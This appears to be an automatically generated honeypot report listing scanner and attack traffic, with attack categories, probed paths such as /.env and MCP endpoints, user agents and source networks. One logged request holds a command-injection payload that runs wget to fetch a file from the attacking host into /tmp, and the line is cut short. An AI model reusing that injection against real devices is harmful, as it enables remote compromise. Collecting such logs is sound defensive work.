Live data from [http-honeypot](https://github.com/eduardoklein/http-honeypot), updated every hour.
Source addresses are cut to their network. Request bodies and headers are not listed.

# Honeypot report

Requests: 927. Unreadable lines: 0.

## Bait chain

Networks that requested `/.env`: 3. Networks that sent the bait password: 0 (none).

## Latest requests

| Time (UTC) | Network | Method | Path | Category |
|---|---|---|---|---|
| 2027-01-01T13:51:38 | 45.148.10.0/24 | `GET` | `/.env` | Secret hunting |
| 2027-01-01T13:49:04 | 2.26.172.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T13:49:04 | 2.26.172.0/24 | `GET` | `/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest` | Product fingerprinting |
| 2027-01-01T13:45:14 | 94.102.49.0/24 | `GET` | `/favicon.ico` | Home page visit |
| 2027-01-01T13:45:14 | 94.102.49.0/24 | `GET` | `/.well-known/security.txt` | Other scan |
| 2027-01-01T13:45:14 | 94.102.49.0/24 | `GET` | `/sitemap.xml` | Other scan |
| 2027-01-01T13:45:13 | 94.102.49.0/24 | `GET` | `/robots.txt` | Home page visit |
| 2027-01-01T13:45:13 | 94.102.49.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T13:41:39 | 47.238.163.0/24 | `GET` | `/favicon.ico` | Home page visit |
| 2027-01-01T13:41:39 | 47.238.163.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T13:35:20 | 66.228.53.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T13:19:24 | 185.242.3.0/24 | `POST` | `/` | Command injection |
| 2027-01-01T13:19:24 | 185.242.3.0/24 | `POST` | `/forum/` | Command injection |
| 2027-01-01T13:19:24 | 185.242.3.0/24 | `POST` | `/template/aui/text-inline.vm` | Command injection |
| 2027-01-01T13:19:24 | 185.242.3.0/24 | `GET` | `/actuator/gateway/routes/pwn` | Product fingerprinting |
| 2027-01-01T13:19:24 | 185.242.3.0/24 | `PUT` | `/SDK/webLanguage` | Command injection |
| 2027-01-01T13:19:24 | 185.242.3.0/24 | `POST` | `/ubus/` | Command injection |
| 2027-01-01T13:19:24 | 185.242.3.0/24 | `POST` | `/` | Home page visit |
| 2027-01-01T13:19:24 | 185.242.3.0/24 | `POST` | `/conf_mail.php` | Command injection |
| 2027-01-01T13:19:24 | 185.242.3.0/24 | `GET` | `/goform/formSysCmd?sysCmd=wget%20-qO%20%2Ftmp%2Fl%20http%3A%2F%2F185.242.3.x%2` | Command injection |

## Attack categories

| Category (ATT&CK) | Requests |
|---|---|
| Secret hunting (T1552.001) | 210 |
| Home page visit (T1595) | 174 |
| Other scan (T1595) | 164 |
| Self-identified scanner (T1595) | 75 |
| CMS or admin probe (T1595.003) | 72 |
| Command injection (T1190) | 67 |
| Product fingerprinting (T1595.002) | 60 |
| TLS on the HTTP port (T1595) | 48 |
| Other protocol probe (T1595) | 33 |
| MCP server probe (T1595.003) | 12 |
| RDP probe (T1595) | 6 |
| Open proxy check (T1090) | 3 |
| Path traversal (T1190) | 2 |
| Login attempt (T1110) | 1 |

## Top paths

| Path | Requests |
|---|---|
| `/` | 201 |
| `/favicon.ico` | 33 |
| `/boaform/adminformLogout//boaform/admin/login.asp` | 24 |
| `/api/v1/version` | 10 |
| `/@vite/client` | 9 |
| `/.env` | 8 |
| `/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest` | 6 |
| `????` | 6 |
| `/admin/config.php` | 6 |
| `PRI * HTTP/2.0` | 5 |
| `/cgi-bin/luci/;stok=/locale?form=country` | 4 |
| `/robots.txt` | 4 |
| `/api/mcp` | 3 |
| `/mcp/` | 3 |
| `/mcp` | 3 |

## Top user agents

| User agent | Requests |
|---|---|
| `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)` | 417 |
| `-` | 118 |
| `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/12` | 79 |
| `Mozilla/5.0` | 52 |
| `Mozilla/5.0 (Macintosh; Intel Mac OS X 13_1) AppleWebKit/537.36 (KHTML, like Gec` | 45 |
| `Mozilla/5.0 zgrab/0.x` | 29 |
| `Mozilla/5.0 (compatible; Infrawatch/1.0; +https://infrawat.ch/)` | 23 |
| `Mozilla/5.0 (compatible; GenomeCrawlerd/1.0; +https://www.nokia.com/genomecrawle` | 14 |
| `Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126` | 12 |
| `Go-http-client/1.1` | 11 |
| `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/15` | 10 |
| `Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)` | 10 |
| `Mozilla/5.0 (compatible; AssetCollector/0.1)` | 10 |
| `xfa1` | 10 |
| `Hello from Palo Alto Networks, find out more about our scans in https://docs-cor` | 8 |

## Top source networks

| Network | Requests |
|---|---|
| 130.12.182.0/24 | 382 |
| 185.242.3.0/24 | 77 |
| 134.122.66.0/24 | 36 |
| 216.180.246.0/24 | 16 |
| 172.236.228.0/24 | 13 |
| 47.242.74.0/24 | 10 |
| 149.245.192.0/24 | 9 |
| 190.2.145.0/24 | 9 |
| 2.26.172.0/24 | 8 |
| 106.75.65.0/24 | 8 |
| 64.205.72.0/24 | 7 |
| 2.57.17.0/24 | 7 |
| 103.170.40.0/24 | 7 |
| 172.104.11.0/24 | 7 |
| 65.49.1.0/24 | 7 |

## Requests per day

| Day | Requests |
|---|---|
| 2026-12-31 | 652 |
| 2027-01-01 | 203 |
| 2026-12-30 | 72 |

